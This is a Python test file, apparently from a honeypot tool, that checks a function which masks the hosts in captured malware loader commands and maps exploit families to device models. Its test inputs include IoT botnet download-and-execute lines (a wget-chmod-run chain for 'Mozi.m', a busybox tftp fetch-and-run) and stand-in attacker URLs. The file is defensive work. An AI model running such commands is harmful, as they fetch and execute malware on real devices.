# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""#4685 : champ loader masqué du bandeau, table exploit→modèle de device."""
from sas_banc import bandeau, devices


def test_loader_masque_wget():
    texte = "cd /var; wget http://203.0.113.5:8088/Mozi.m; chmod +x Mozi.m; ./Mozi.m"
    out = bandeau._loaders(texte)
    assert out == ["http://<ip>:8088/Mozi.m"]
    assert "203.0.113" not in " ".join(out)


def test_loader_tftp_busybox():
    texte = "busybox tftp -g -r tftp.sh 198.51.100.7; sh tftp.sh"
    out = bandeau._loaders(texte)
    assert "tftp://<ip>/tftp.sh" in out


def test_loader_borne_et_dedup():
    texte = "\n".join(f"wget http://203.0.113.5:80/a{i}" for i in range(10)) + "\nwget http://203.0.113.5:80/a0"
    out = bandeau._loaders(texte)
    assert len(out) == bandeau.LOADERS_MAX and len(set(out)) == len(out)


def test_table_generique_par_defaut():
    assert devices.modele_pour("upnp-soap-wanipconn", modeles_presents=[]) == "iot-telnet-busybox"
    assert devices.modele_pour(None, modeles_presents=["routeur-upnp-realtek"]) == "iot-telnet-busybox"
    assert devices.modele_pour("inconnu", modeles_presents=["routeur-upnp-realtek"]) == "iot-telnet-busybox"


def test_table_fidele_si_present():
    assert devices.modele_pour("upnp-soap-wanipconn",
                               modeles_presents=["routeur-upnp-realtek", "generique"]) == "routeur-upnp-realtek"


def test_table_json_valide_et_modeles_bien_formes():
    t = devices.charger()
    assert t["defaut"] == "iot-telnet-busybox"
    for v in t["familles"].values():
        assert devices._MODELE.fullmatch(v)


def test_loader_masque_ip_decimale_hex_et_domaine():
    # Formes que busybox wget accepte : entier décimal, hexadécimal — et un domaine C2. Aucune ne doit fuir.
    for texte, attendu in [
        ("wget http://3232235521/x", "http://<ip>/x"),
        ("wget http://0x7f000001:80/a", "http://<ip>:80/a"),
        ("tftp://evil.example.com/m", "tftp://<ip>/m"),
        ("curl http://user:pass@203.0.113.9:8080/p", "http://<ip>:8080/p"),
    ]:
        out = bandeau._loaders(texte)
        assert out == [attendu], (texte, out)
        for fuite in ("3232235521", "0x7f000001", "evil.example.com", "203.0.113", "user", "pass"):
            assert fuite not in " ".join(out), (texte, fuite)
